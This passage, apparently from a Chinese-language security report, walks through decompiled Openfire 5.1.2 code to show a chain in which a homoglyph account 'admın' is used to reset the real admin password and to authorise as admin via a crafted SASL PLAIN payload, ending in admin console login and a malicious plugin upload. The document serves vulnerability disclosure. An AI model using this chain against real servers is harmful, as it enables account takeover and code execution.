XMPP `jabber:iq:register` 的 `set` IQ 被送入以下 handler；没有会话时返回错误，但未认证的已连接会话仍可进入 `set` 分支。下列两个片段来自同一大函数，中间省略 `get` 查询分支。

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/openfire/handler/IQRegisterHandler.java`, generated lines 100–111 (JADX 1.5.6, bounded exact excerpt).**

```java
    public IQ handleIQ(IQ packet) throws PacketException, UnauthorizedException {
        String username;
        User newUser;
        ClientSession session = this.sessionManager.getSession(packet.getFrom());
        IQ reply = null;
        if (session == null) {
            Log.warn("Error during registration. No session found for '{}'", packet.getFrom());
            IQ reply2 = IQ.createResultIQ(packet);
            reply2.setChildElement(packet.getChildElement().createCopy());
            reply2.setError(PacketError.Condition.internal_server_error);
            return reply2;
        }
```

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/openfire/handler/IQRegisterHandler.java`, generated lines 149–298 (JADX 1.5.6, bounded exact excerpt).**

```java
        } else if (IQ.Type.set.equals(packet.getType())) {
            try {
                Element iqElement = packet.getChildElement();
                if (iqElement.element("remove") == null) {
                    String password = null;
                    String email = null;
                    String name = null;
                    Element formElement = iqElement.element("x");
                    if (formElement != null) {
                        DataForm registrationForm = new DataForm(formElement);
                        List<String> values = registrationForm.getField("username").getValues();
                        username = !values.isEmpty() ? values.get(0) : " ";
                        FormField field2 = registrationForm.getField("password");
                        if (field2 != null) {
                            List<String> values2 = field2.getValues();
                            password = !values2.isEmpty() ? values2.get(0) : " ";
                        }
                        FormField field3 = registrationForm.getField("email");
                        if (field3 != null) {
                            List<String> values3 = field3.getValues();
                            email = !values3.isEmpty() ? values3.get(0) : " ";
                        }
                        FormField field4 = registrationForm.getField("name");
                        if (field4 != null) {
                            List<String> values4 = field4.getValues();
                            name = !values4.isEmpty() ? values4.get(0) : " ";
                        }
                    } else {
                        username = iqElement.elementText("username");
                        password = iqElement.elementText("password");
                        email = iqElement.elementText("email");
                        name = iqElement.elementText("name");
                    }
                    if (email != null && email.matches("\\s*")) {
                        email = null;
                    }
                    if (name != null && name.matches("\\s*")) {
                        name = null;
                    }
                    if (username != null) {
                        Stringprep.nodeprep(username);
                    }
                    if (session.isAuthenticated()) {
                        boolean onlyPassword = false;
                        if (iqElement.elements().size() == 2 && iqElement.element("username") != null && iqElement.element("password") != null) {
                            onlyPassword = true;
                        }
                        if (password != null && !canChangePassword) {
                            IQ reply3 = IQ.createResultIQ(packet);
                            reply3.setChildElement(packet.getChildElement().createCopy());
                            reply3.setError(PacketError.Condition.forbidden);
                            return reply3;
                        }
                        if (!onlyPassword && !registrationEnabled) {
                            IQ reply4 = IQ.createResultIQ(packet);
                            reply4.setChildElement(packet.getChildElement().createCopy());
                            reply4.setError(PacketError.Condition.forbidden);
                            return reply4;
                        }
                        User user2 = this.userManager.getUser(session.getUsername());
                        if (user2.getUsername().equalsIgnoreCase(username)) {
                            if (password != null && !password.trim().isEmpty()) {
                                user2.setPassword(password);
                            }
                            if (!onlyPassword) {
                                user2.setEmail(email);
                            }
                            newUser = user2;
                        } else {
                            if (password == null || password.trim().isEmpty()) {
                                IQ reply5 = IQ.createResultIQ(packet);
                                reply5.setChildElement(packet.getChildElement().createCopy());
                                reply5.setError(PacketError.Condition.not_acceptable);
                                return reply5;
                            }
                            newUser = this.userManager.createUser(username, password, null, email);
                        }
                    } else {
                        if (!registrationEnabled) {
                            IQ reply6 = IQ.createResultIQ(packet);
                            reply6.setChildElement(packet.getChildElement().createCopy());
                            reply6.setError(PacketError.Condition.forbidden);
                            return reply6;
                        }
                        if (password == null || password.trim().isEmpty()) {
                            IQ reply7 = IQ.createResultIQ(packet);
                            reply7.setChildElement(packet.getChildElement().createCopy());
                            reply7.setError(PacketError.Condition.not_acceptable);
                            return reply7;
                        }
                        newUser = this.userManager.createUser(username, password, name, email);
                    }
                    if (newUser != null && name != null && !name.equals(newUser.getName())) {
                        newUser.setName(name);
                    }
                    reply = IQ.createResultIQ(packet);
                } else if (!registrationEnabled) {
                    reply = IQ.createResultIQ(packet);
                    reply.setChildElement(packet.getChildElement().createCopy());
                    reply.setError(PacketError.Condition.forbidden);
                } else {
                    if (!session.isAuthenticated()) {
                        throw new UnauthorizedException();
                    }
                    User user3 = this.userManager.getUser(session.getUsername());
                    this.userManager.deleteUser(user3);
                    this.rosterManager.deleteRoster(session.getAddress());
                    GroupManager.getInstance().deleteUser(user3);
                    IQ reply8 = IQ.createResultIQ(packet);
                    session.process(reply8);
                    Thread.sleep(10L);
                    StreamError error = new StreamError(StreamError.Condition.not_authorized);
                    for (ClientSession sess : this.sessionManager.getSessions(XMPPServer.getInstance().createJID(user3.getUsername(), null))) {
                        sess.close(error);
                    }
                    reply = null;
                }
            } catch (IllegalArgumentException e2) {
                reply = IQ.createResultIQ(packet);
                reply.setChildElement(packet.getChildElement().createCopy());
                reply.setError(PacketError.Condition.not_acceptable);
                Log.warn(e2.getMessage(), e2);
            } catch (UnsupportedOperationException e3) {
                reply = IQ.createResultIQ(packet);
                reply.setChildElement(packet.getChildElement().createCopy());
                reply.setError(PacketError.Condition.not_allowed);
            } catch (UserAlreadyExistsException e4) {
                reply = IQ.createResultIQ(packet);
                reply.setChildElement(packet.getChildElement().createCopy());
                reply.setError(PacketError.Condition.conflict);
            } catch (UserNotFoundException e5) {
                reply = IQ.createResultIQ(packet);
                reply.setChildElement(packet.getChildElement().createCopy());
                reply.setError(PacketError.Condition.bad_request);
            } catch (StringprepException e6) {
                reply = IQ.createResultIQ(packet);
                reply.setChildElement(packet.getChildElement().createCopy());
                reply.setError(PacketError.Condition.jid_malformed);
            } catch (Exception e7) {
                reply = IQ.createResultIQ(packet);
                reply.setChildElement(packet.getChildElement().createCopy());
                reply.setError(PacketError.Condition.internal_server_error);
                Log.error(e7.getMessage(), e7);
            }
        }
        if (reply == null) {
            return null;
        }
        session.process(reply);
        return null;
```

首次请求的 `<username>` 为 `admın`、`<password>` 为随机自设密码；`session.isAuthenticated()` 为 false，`registrationEnabled` 为 true，密码非空，执行 `createUser(username, password, name, email)` 并返回成功 IQ。第二次请求在已绑定的会话中提交 `<username>admin</username>` 与新口令；此时 `session.isAuthenticated()` 为 true，`onlyPassword` 为 true，`canChangePassword` 为 true，`getUser(session.getUsername())` 取得真实 `admin`。`user2.getUsername().equalsIgnoreCase(username)` 为 true，故执行 `user2.setPassword(password)`；这里没有要求输入旧管理员密码。若禁用密码修改，前面的 forbidden 分支会阻止该步。

`createUser` 的最终账户键先经过 libidn `nodeprep`，随后交给 provider。

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/openfire/user/UserManager.java`, generated lines 102–128 (JADX 1.5.6, bounded exact excerpt).**

```java
    public User createUser(String username, String password, String name, String email) throws UserAlreadyExistsException {
        if (provider.isReadOnly()) {
            throw new UnsupportedOperationException("User provider is read-only.");
        }
        if (username == null || username.isEmpty()) {
            throw new IllegalArgumentException("Null or empty username.");
        }
        if (password == null || password.isEmpty()) {
            throw new IllegalArgumentException("Null or empty password.");
        }
        try {
            username = Stringprep.nodeprep(username);
            if (provider.isNameRequired() && (name == null || name.matches("\\s*"))) {
                throw new IllegalArgumentException("Invalid or empty name specified with provider that requires name. User: " + username + " Name: " + name);
            }
            if (provider.isEmailRequired() && !StringUtils.isValidEmailAddress(email)) {
                throw new IllegalArgumentException("Invalid or empty email address specified with provider that requires email address. User: " + username + " Email: " + email);
            }
            User user = provider.createUser(username, password, name, email);
            this.userCache.put(username, user);
            Map<String, Object> params = Collections.emptyMap();
            UserEventDispatcher.dispatchEvent(user, UserEventDispatcher.EventType.user_created, params);
            return user;
        } catch (StringprepException se) {
            throw new IllegalArgumentException("Invalid username: " + username, se);
        }
    }
```

**`../../extracted/openfire/lib/libidn-1.35.jar` → `gnu/inet/encoding/Stringprep.java`, generated lines 53–85 (JADX 1.5.6, bounded exact excerpt).**

```java
    public static String nodeprep(String str) throws StringprepException, NullPointerException {
        return nodeprep(str, false);
    }

    public static String nodeprep(String str, boolean z) throws StringprepException, NullPointerException {
        if (str == null) {
            throw new NullPointerException();
        }
        RangeSet.Range rangeCreateTextRange = RangeSet.createTextRange(str);
        if (onlyPassThrough(NODEPREP_PASSTHROUGH_RANGES, rangeCreateTextRange)) {
            return str;
        }
        if (!z && RANGE_A1.containsAnyCodePoint(str, rangeCreateTextRange)) {
            throw new StringprepException(StringprepException.CONTAINS_UNASSIGNED);
        }
        StringBuilder sb = new StringBuilder(str);
        filter(sb, RANGE_B1);
        map(sb, RFC3454.B2search, RFC3454.B2replace);
        StringBuilder sb2 = new StringBuilder(NFKC.normalizeNFKC(sb.toString()));
        RangeSet.Range rangeCreateTextRange2 = RangeSet.createTextRange(sb2);
        if (RANGE_C3_TO_C8_C11_12_21_22_NP_PROHIB.containsAnyCodePoint(sb2, rangeCreateTextRange2)) {
            throw new StringprepException(StringprepException.CONTAINS_PROHIBITED);
        }
        boolean zContainsAnyCodePoint = RANGE_D1.containsAnyCodePoint(sb2, rangeCreateTextRange2);
        boolean zContainsAnyCodePoint2 = RANGE_D2.containsAnyCodePoint(sb2, rangeCreateTextRange2);
        if (zContainsAnyCodePoint && zContainsAnyCodePoint2) {
            throw new StringprepException(StringprepException.BIDI_BOTHRAL);
        }
        if (zContainsAnyCodePoint && (!RANGE_D1.contains(sb2.charAt(0)) || !RANGE_D1.contains(sb2.charAt(sb2.length() - 1)))) {
            throw new StringprepException(StringprepException.BIDI_LTRAL);
        }
        return sb2.toString();
    }
```

对这版 libidn 1.35 的独立 Java 检查得到 `nodeprep("admın") == "admın"`，而 Java 字符串 `"admın".equals("admin")` 为 false、`"admin".equalsIgnoreCase("admın")` 为 true。这里是两种不同等价规则的冲突；不能把视觉相似误写成存储时已合并。

#### 3.2 SASL 先验密，再授权为另一个账户

PLAIN 载荷在脚本中是 UTF-8 `admin\0admın\0<注册密码>` 的 Base64；首字段是所请求的 `authzid`，第二字段是实际验密的 `authcid`。以下函数把两者分别传入密码回调和授权回调。

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/openfire/sasl/SaslServerPlainImpl.java`, generated lines 36–83 (JADX 1.5.6, bounded exact excerpt).**

```java
    public byte[] evaluateResponse(byte[] response) throws SaslException {
        if (this.completed) {
            throw new IllegalStateException("PLAIN authentication already completed");
        }
        if (this.aborted) {
            throw new IllegalStateException("PLAIN authentication previously aborted due to error");
        }
        try {
            if (response.length != 0) {
                String data = new String(response, StandardCharsets.UTF_8);
                StringTokenizer tokens = new StringTokenizer(data, "\u0000");
                if (tokens.countTokens() > 2) {
                    this.authzid = tokens.nextToken();
                    this.authcid = tokens.nextToken();
                } else {
                    this.authcid = tokens.nextToken();
                    this.authzid = AuthorizationManager.map(this.authcid);
                }
                this.password = tokens.nextToken();
                Callback nameCallback = new NameCallback("PLAIN authentication ID: ", this.authcid);
                VerifyPasswordCallback vpcb = new VerifyPasswordCallback(this.password.toCharArray());
                this.cbh.handle(new Callback[]{nameCallback, vpcb});
                if (vpcb.getVerified()) {
                    vpcb.clearPassword();
                    Callback authorizeCallback = new AuthorizeCallback(this.authcid, this.authzid);
                    this.cbh.handle(new Callback[]{authorizeCallback});
                    if (authorizeCallback.isAuthorized()) {
                        this.authzid = authorizeCallback.getAuthorizedID();
                        this.completed = true;
                        return null;
                    }
                    this.completed = true;
                    this.authzid = null;
                    throw new SaslException("PLAIN: user not authorized: " + this.authcid);
                }
                throw new SaslException("PLAIN: user not authorized: " + this.authcid);
            }
            int i = this.counter;
            this.counter = i + 1;
            if (i > 1) {
                throw new SaslException("PLAIN expects a response");
            }
            return null;
        } catch (IOException | NoSuchElementException | UnsupportedCallbackException e) {
            this.aborted = true;
            throw new SaslException("PLAIN authentication failed for: " + this.authzid, e);
        }
    }
```

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/openfire/net/XMPPCallbackHandler.java`, generated lines 25–77 (JADX 1.5.6, bounded exact excerpt).**

```java
    public void handle(Callback[] callbacks) throws UnsupportedCallbackException, IOException {
        String name = null;
        for (Callback callback : callbacks) {
            if (callback instanceof RealmCallback) {
                ((RealmCallback) callback).setText(XMPPServer.getInstance().getServerInfo().getXMPPDomain());
            } else if (callback instanceof NameCallback) {
                name = ((NameCallback) callback).getName();
                if (name == null) {
                    name = ((NameCallback) callback).getDefaultName();
                }
                Log.trace("NameCallback: {}", name);
            } else if (callback instanceof PasswordCallback) {
                try {
                    ((PasswordCallback) callback).setPassword(AuthFactory.getPassword(name).toCharArray());
                    Log.trace("PasswordCallback");
                } catch (UnsupportedOperationException | UserNotFoundException e) {
                    throw new IOException(e.toString());
                }
            } else if (callback instanceof VerifyPasswordCallback) {
                Log.trace("VerifyPasswordCallback");
                VerifyPasswordCallback vpcb = (VerifyPasswordCallback) callback;
                try {
                    AuthToken at = AuthFactory.authenticate(name, new String(vpcb.getPassword()));
                    vpcb.setVerified(at != null);
                } catch (Exception e2) {
                    vpcb.setVerified(false);
                }
            } else if (callback instanceof AuthorizeCallback) {
                Log.trace("AuthorizeCallback");
                AuthorizeCallback authCallback = (AuthorizeCallback) callback;
                String authcid = authCallback.getAuthenticationID();
                String authzid = authCallback.getAuthorizationID();
                if (authzid != null && authzid.contains("@")) {
                    authzid = authzid.substring(0, authzid.lastIndexOf("@"));
                }
                if (authcid.equals(authzid)) {
                    authzid = AuthorizationManager.map(authcid);
                    Log.trace("No username requested, using {}", authzid);
                }
                if (AuthorizationManager.authorize(authzid, authcid)) {
                    Log.trace("{} authorized to {}", authcid, authzid);
                    authCallback.setAuthorized(true);
                    authCallback.setAuthorizedID(authzid);
                } else {
                    Log.trace("{} not authorized to {}", authcid, authzid);
                    authCallback.setAuthorized(false);
                }
            } else {
                Log.debug("Unsupported callback: {}" + callback.getClass().getSimpleName());
                throw new UnsupportedCallbackException(callback, "Unrecognized Callback");
            }
        }
    }
```

`VerifyPasswordCallback` 使用 `name=admın` 与 Mallory 自设密码调用 `AuthFactory.authenticate`，所以验密成功并未验证管理员口令。接着 `AuthorizeCallback` 保留不同的 `authcid=admın`、`authzid=admin`；它们不满足精确相等的映射分支，而调用 `AuthorizationManager.authorize(admin, admın)`。成功时 callback 的授权 ID 是 `admin`，PLAIN 返回成功。

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/openfire/auth/DefaultAuthorizationPolicy.java`, generated lines 13–79 (JADX 1.5.6, bounded exact excerpt).**

```java
    public static final SystemProperty<Boolean> IGNORE_CASE = SystemProperty.Builder.ofType(Boolean.class).setKey("xmpp.auth.ignorecase").setDefaultValue(true).setDynamic(true).build();

    @Override // org.jivesoftware.openfire.auth.AuthorizationPolicy
    public boolean authorize(String authzid, String authcid) {
        boolean authorized = false;
        String authzUser = authzid;
        String authzRealm = null;
        String authcUser = authcid;
        String authcRealm = null;
        if (authzid.contains("@")) {
            authzUser = authzid.substring(0, authzid.lastIndexOf("@"));
            authzRealm = authzid.substring(authzid.lastIndexOf("@") + 1);
        }
        if (authcid.contains("@")) {
            authcUser = authcid.substring(0, authcid.lastIndexOf("@"));
            authcRealm = authcid.substring(authcid.lastIndexOf("@") + 1);
        }
        if ((!SASLAuthentication.PROXY_AUTH.getValue().booleanValue() || !AdminManager.getInstance().isUserAdmin(authcUser, true)) && !authzUser.equals(authcUser)) {
            if (IGNORE_CASE.getValue().booleanValue()) {
                if (!authzUser.equalsIgnoreCase(authcUser)) {
                    Log.debug("Authorization username {} doesn't match authentication username {}", authzUser, authcUser);
                    return false;
                }
            } else {
                Log.debug("Authorization username {} doesn't match authentication username {}", authzUser, authcUser);
                return false;
            }
        }
        Log.debug("Checking authcRealm");
        if (authcRealm != null) {
            if (authcRealm.equals(XMPPServerInfo.XMPP_DOMAIN.getValue())) {
                Log.trace("authcRealm = {}", XMPPServerInfo.XMPP_DOMAIN.getKey());
                authorized = true;
            } else if (authcRealm.equals(SASLAuthentication.REALM.getValue())) {
                Log.trace("authcRealm = sasl.realm");
                authorized = true;
            } else {
                for (String realm : SASLAuthentication.APPROVED_REALMS.getValue()) {
                    if (authcRealm.equals(realm)) {
                        Log.trace("authcRealm = {} which is approved", realm);
                        authorized = true;
                    } else {
                        Log.trace("authcRealm != {} which is approved", realm);
                    }
                }
            }
        } else {
            authorized = true;
        }
        if (!authorized) {
            return false;
        }
        boolean authorized2 = false;
        Log.debug("Checking authzRealm");
        if (authzRealm != null) {
            if (authzRealm.equals(XMPPServerInfo.XMPP_DOMAIN.getValue())) {
                Log.trace("authcRealm = {}", XMPPServerInfo.XMPP_DOMAIN.getKey());
                authorized2 = true;
            } else if (authcRealm != null && authcRealm.equals(authzRealm)) {
                Log.trace("DefaultAuthorizationPolicy: authcRealm = {} which is approved", authcRealm);
                authorized2 = true;
            }
        } else {
            authorized2 = true;
        }
        return authorized2;
    }
```

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/openfire/auth/AuthorizationManager.java`, generated lines 76–100 (JADX 1.5.6, bounded exact excerpt).**

```java
    public static boolean authorize(String authzid, String authcid) {
        for (AuthorizationPolicy ap : authorizationPolicies) {
            Log.trace("Trying if AuthorizationPolicy {} authorizes {} to act as {}", new Object[]{ap.name(), authcid, authzid});
            if (ap.authorize(authzid, authcid)) {
                try {
                    UserManager.getUserProvider().loadUser(authzid);
                    return true;
                } catch (UserNotFoundException nfe) {
                    Log.debug("User {} not found ", authzid, nfe);
                    if (!JiveGlobals.getBooleanProperty("xmpp.auth.autoadd", false) || UserManager.getUserProvider().isReadOnly() || UserManager.getUserProvider().isNameRequired() || UserManager.getUserProvider().isEmailRequired()) {
                        return false;
                    }
                    try {
                        UserManager.getInstance().createUser(authzid, StringUtils.randomString(8), null, null);
                        Log.info("AuthorizationManager: User {} created.", authzid);
                        return true;
                    } catch (UserAlreadyExistsException uaee) {
                        Log.error("AuthorizationManager: User {} already exists while attempting to add user.", authzid, uaee);
                        return false;
                    }
                }
            }
        }
        return false;
    }
```

默认 `IGNORE_CASE=true`。对无 realm 的两个值，`authzUser.equals(authcUser)` 为 false、`authzUser.equalsIgnoreCase(authcUser)` 为 true，故“不匹配即拒绝”的分支未执行。两个 realm 都是 null，两个 realm 检查分别置 true，策略返回 true。`AuthorizationManager` 还要求 `loadUser("admin")` 成功；本 VM 中管理员账户存在，所以返回 true。这不是任意不存在用户名的自动授权。若 `xmpp.auth.ignorecase=false`，且没有其他授权策略放行，该比较路径返回 false。

下面的会话代码说明认证 token 如何设定会话 JID，以及后续 `getUsername()` 为什么返回地址节点。运行记录中的绑定结果 `admin@192.168.247.128/laboris` 同时验证了这条路径的实际效果。

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/openfire/session/LocalClientSession.java`, generated lines 342–367 (JADX 1.5.6, bounded exact excerpt).**

```java
    public String getUsername() throws UserNotFoundException {
        if (this.authToken == null) {
            throw new UserNotFoundException();
        }
        return getAddress().getNode();
    }

    public void setAuthToken(AuthToken auth) {
        this.authToken = auth;
    }

    public void setAuthToken(AuthToken auth, @Nonnull String resource) {
        JID jid;
        if (auth.isAnonymous()) {
            jid = new JID(resource, getServerName(), resource);
        } else {
            jid = new JID(auth.getUsername(), getServerName(), resource);
        }
        setAddress(jid);
        this.authToken = auth;
        setStatus(Session.Status.AUTHENTICATED);
        if (!auth.isAnonymous()) {
            setDefaultList(PrivacyListManager.getInstance().getDefaultPrivacyList(auth.getUsername()));
        }
        this.sessionManager.addSession(this);
    }
```

#### 3.3 HTTP 管理登录与插件执行

打包的 `web.xml` 将 `AuthCheck` 过滤器覆盖到 `*.jsp`。

**`../../extracted/openfire/plugins/admin/webapp/WEB-INF/web.xml`, lines 68–71 (packaged original text).**

```xml
    <filter-mapping>
        <filter-name>AuthCheck</filter-name>
        <url-pattern>*.jsp</url-pattern>
    </filter-mapping>
```

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/admin/AuthCheckFilter.java`, generated lines 142–177 (JADX 1.5.6, bounded exact excerpt).**

```java
    public void doFilter(ServletRequest req, ServletResponse res, FilterChain chain) throws ServletException, IOException {
        HttpServletRequest request = (HttpServletRequest) req;
        HttpServletResponse response = (HttpServletResponse) res;
        response.setHeader("X-Frame-Options", JiveGlobals.getProperty("adminConsole.frame-options", "SAMEORIGIN"));
        String loginPage = this.defaultLoginPage;
        if (loginPage == null) {
            loginPage = request.getContextPath() + (AuthFactory.isOneTimeAccessTokenEnabled() ? "/loginToken.jsp" : "/login.jsp");
        }
        String url = request.getRequestURI().substring(1);
        if (url.startsWith("plugins/")) {
            url = url.substring("plugins/".length());
        }
        boolean doExclude = false;
        for (String exclude : excludes) {
            if (testURLPassesExclude(url, exclude)) {
                doExclude = true;
                break;
            }
        }
        if ((!doExclude || IP_ACCESS_IGNORE_EXCLUDES.getValue().booleanValue()) && (!passesBlocklist(req) || !passesAllowList(req))) {
            response.sendError(403);
            return;
        }
        if (!doExclude) {
            WebManager manager = new WebManager();
            manager.init(request, response, request.getSession(), this.context);
            boolean haveOneTimeToken = manager.getAuthToken() instanceof AuthToken.OneTimeAuthToken;
            User loggedUser = manager.getUser();
            boolean loggedAdmin = loggedUser == null ? false : this.adminManager.isUserAdmin(loggedUser.getUsername(), true);
            if (!haveOneTimeToken && !loggedAdmin && !authUserFromRequest(request)) {
                response.sendRedirect(getRedirectURL(request, loginPage, null));
                return;
            }
        }
        chain.doFilter(req, res);
    }
```

因此未登录 `/plugin-admin.jsp` 会在过滤器中被重定向；第 4 节的独立原始请求证实 302。真实 `admin` 口令被改变后，脚本的 HTTP 登录提交 `username=admin`、新密码与匹配的 CSRF cookie/字段。登录页核对管理员资格、调用 `AuthFactory.authenticate` 并把 token 放入会话。此处仅展示生成 JSP 的关键连续段；其 HTML 模板和其他认证机制不在此段。

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/openfire/admin/login_jsp.java`, generated lines 220–266 (JADX 1.5.6, bounded exact excerpt).**

```java
                String username = ParamUtils.getParameter(request, "username");
                String password = ParamUtils.getParameter(request, "password");
                String url = StringUtils.escapeHTMLTags(ParamUtils.getParameter(request, "url"));
                String secret = ParamUtils.getParameter(request, "secret");
                String nodeID = ParamUtils.getParameter(request, "nodeID");
                ParamUtils.getParameter(request, "nonce");
                AuthToken authToken = null;
                Map<String, String> errors = new HashMap<>();
                boolean login = ParamUtils.getBooleanParameter(request, "login");
                Cookie csrfCookie = CookieUtils.getCookie(request, "csrf");
                String csrfParam = ParamUtils.getParameter(request, "csrf");
                if (login && (csrfCookie == null || csrfParam == null || !csrfCookie.getValue().equals(csrfParam))) {
                    login = false;
                    errors.put("csrf", "CSRF Failure!");
                }
                String csrfParam2 = StringUtils.randomString(15);
                CookieUtils.setCookie(request, response, "csrf", csrfParam2, -1);
                pageContext.setAttribute("csrf", csrfParam2);
                if (login) {
                    String loginUsername = username;
                    if (loginUsername != null) {
                        loginUsername = JID.escapeNode(loginUsername);
                    }
                    try {
                        if (secret != null && nodeID != null) {
                            if (!StringUtils.hash(AdminConsolePlugin.secret).equals(secret) || !ClusterManager.isClusterMember(Base64.getUrlDecoder().decode(nodeID))) {
                                throw new UnauthorizedException("SSO failed. Invalid secret or node ID was provided");
                            }
                            authToken = AuthToken.generateUserToken(loginUsername);
                        } else if (loginUsername == null) {
                            errors.put("unauthorized", LocaleUtils.getLocalizedString("login.failed.unauthorized"));
                        } else {
                            if (LoginLimitManager.getInstance().hasHitConnectionLimit(loginUsername, request.getRemoteAddr())) {
                                throw new UnauthorizedException("User '" + loginUsername + "' or address '" + request.getRemoteAddr() + "' has his login attempt limit.");
                            }
                            if (!AdminManager.getInstance().isUserAdmin(loginUsername, true)) {
                                throw new UnauthorizedException("User '" + loginUsername + "' not allowed to login.");
                            }
                            authToken = AuthFactory.authenticate(loginUsername, password);
                            session = admin.invalidateSession();
                        }
                        if (errors.isEmpty()) {
                            LoginLimitManager.getInstance().recordSuccessfulAttempt(loginUsername, request.getRemoteAddr());
                            session.setAttribute("jive.admin.authToken", authToken);
                            response.sendRedirect(go(url));
                            _jspxFactory.releasePageContext(pageContext);
                            return;
```

插件上传 servlet 具有 `/plugin-admin.jsp` 路由和默认启用的上传开关。

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/admin/servlet/PluginServlet.java`, generated lines 27–33 (JADX 1.5.6, bounded exact excerpt).**

```java
@WebServlet({"/plugin-admin.jsp"})
@MultipartConfig
public class PluginServlet extends HttpServlet {
    private static final Logger Log = LoggerFactory.getLogger(PluginServlet.class);
    public static final SystemProperty<Boolean> PLUGINS_UPLOAD_ENABLED = SystemProperty.Builder.ofType(Boolean.class).setKey("plugins.upload.enabled").setDefaultValue(true).setDynamic(true).build();
    public static final SystemProperty<Boolean> CONTENTTYPE_CHECK_ENABLED = SystemProperty.Builder.ofType(Boolean.class).setKey("plugins.upload.content-type-check.enabled").setDefaultValue(false).setDynamic(true).build();
    public static final SystemProperty<List<String>> EXPECTED_CONTENTTYPE = SystemProperty.Builder.ofType(List.class).setKey("plugins.upload.content-type-check.expected-value").setDefaultValue(List.of("application/x-java-archive", "application/java-archive")).setDynamic(true).buildList(String.class);
```

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/admin/servlet/PluginServlet.java`, generated lines 57–142 (JADX 1.5.6, bounded exact excerpt).**

```java
    protected void doPost(HttpServletRequest request, HttpServletResponse response) throws ServletException, IOException {
        doCommon(request, response);
        WebManager webManager = (WebManager) request.getAttribute("webManager");
        PluginManager pluginManager = (PluginManager) request.getAttribute("pluginManager");
        boolean uploadEnabled = ((Boolean) request.getAttribute("uploadEnabled")).booleanValue();
        String deletePlugin = ParamUtils.getParameter(request, "deleteplugin");
        String reloadPlugin = ParamUtils.getParameter(request, "reloadplugin");
        boolean uploadPlugin = request.getParameter("uploadplugin") != null;
        Cookie csrfCookie = CookieUtils.getCookie(request, "csrf");
        String csrfParam = ParamUtils.getParameter(request, "csrf");
        boolean csrfError = csrfCookie == null || csrfParam == null || !csrfCookie.getValue().equals(csrfParam);
        String newCsrfParam = StringUtils.randomString(15);
        CookieUtils.setCookie(request, response, "csrf", newCsrfParam, -1);
        request.setAttribute("csrf", newCsrfParam);
        if (csrfError) {
            response.sendRedirect("plugin-admin.jsp?csrfError=true");
            return;
        }
        if (deletePlugin != null) {
            pluginManager.deletePlugin(deletePlugin);
            webManager.logEvent("deleted plugin " + deletePlugin, null);
            response.sendRedirect("plugin-admin.jsp?deletesuccess=true");
            return;
        }
        if (reloadPlugin != null) {
            if (pluginManager.reloadPlugin(reloadPlugin)) {
                webManager.logEvent("reloaded plugin " + reloadPlugin, null);
                response.sendRedirect("plugin-admin.jsp?reloadsuccess=true");
                return;
            } else {
                response.sendRedirect("plugin-admin.jsp?reloadsuccess=false");
                return;
            }
        }
        if (uploadEnabled && uploadPlugin) {
            boolean installed = false;
            try {
                Part uploadedPlugin = request.getPart("uploadfile");
                String fileName = uploadedPlugin.getSubmittedFileName();
                String contentType = uploadedPlugin.getContentType();
                Log.debug("Uploaded plugin '{}' content type: '{}'.", fileName, contentType);
                if (fileName == null) {
                    Log.error("Ignoring uploaded file: No filename specified for file upload.");
                    response.sendRedirect("plugin-admin.jsp?uploadsuccess=false");
                    return;
                }
                if (CONTENTTYPE_CHECK_ENABLED.getValue().booleanValue() && EXPECTED_CONTENTTYPE.getValue().stream().noneMatch(v -> {
                    return v.equalsIgnoreCase(contentType);
                })) {
                    Log.error("Ignoring uploaded file: Content type '{}' of uploaded file '{}' does not match any of the expected content types: {}", new Object[]{contentType, fileName, String.join(", ", EXPECTED_CONTENTTYPE.getValue())});
                    response.sendRedirect("plugin-admin.jsp?uploadsuccess=false");
                    return;
                }
                try {
                    InputStream is = uploadedPlugin.getInputStream();
                    try {
                        installed = XMPPServer.getInstance().getPluginManager().installPlugin(is, fileName);
                        if (!installed) {
                            Log.error("Plugin manager failed to install plugin: " + fileName);
                        } else {
                            webManager.logEvent("uploaded plugin " + fileName, null);
                        }
                        if (is != null) {
                            is.close();
                        }
                    } catch (Throwable th) {
                        if (is != null) {
                            try {
                                is.close();
                            } catch (Throwable th2) {
                                th.addSuppressed(th2);
                            }
                        }
                        throw th;
                    }
                } catch (IOException e) {
                    Log.error("Unable to open file stream for uploaded file: " + fileName, e);
                    response.sendRedirect("plugin-admin.jsp?uploadsuccess=false");
                    return;
                }
            } catch (Exception e2) {
                Log.error("Unable to upload plugin file.", e2);
            }
            response.sendRedirect("plugin-admin.jsp?uploadsuccess=" + installed);
        }
    }
```

脚本传 `uploadplugin`、与 cookie 相同的 `csrf` 和名为 `uploadfile` 的插件 JAR。过滤器先要求管理员会话；servlet 的 CSRF 检查通过、`uploadEnabled && uploadPlugin` 为 true，然后读取上传文件并调用 `installPlugin`。脚本只以最终 URL 中的 `uploadsuccess=true` 判断该 POST 的接受状态；原始 POST 报文和原始重定向响应没有留存。

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/openfire/container/PluginManager.java`, generated lines 127–191 (JADX 1.5.6, bounded exact excerpt).**

```java
    public boolean installPlugin(InputStream in, String pluginFilename) {
        if (pluginFilename == null || pluginFilename.isEmpty()) {
            Log.error("Error installing plugin: pluginFilename was null or empty.");
            return false;
        }
        if (in == null) {
            Log.error("Error installing plugin '{}': Input stream was null.", pluginFilename);
            return false;
        }
        try {
            BufferedInputStream bin = new BufferedInputStream(in);
            try {
                boolean magicNumberCheckEnabled = JiveGlobals.getBooleanProperty("plugins.upload.magic-number-check.enabled", true);
                if (magicNumberCheckEnabled && !validMagicNumbers(bin)) {
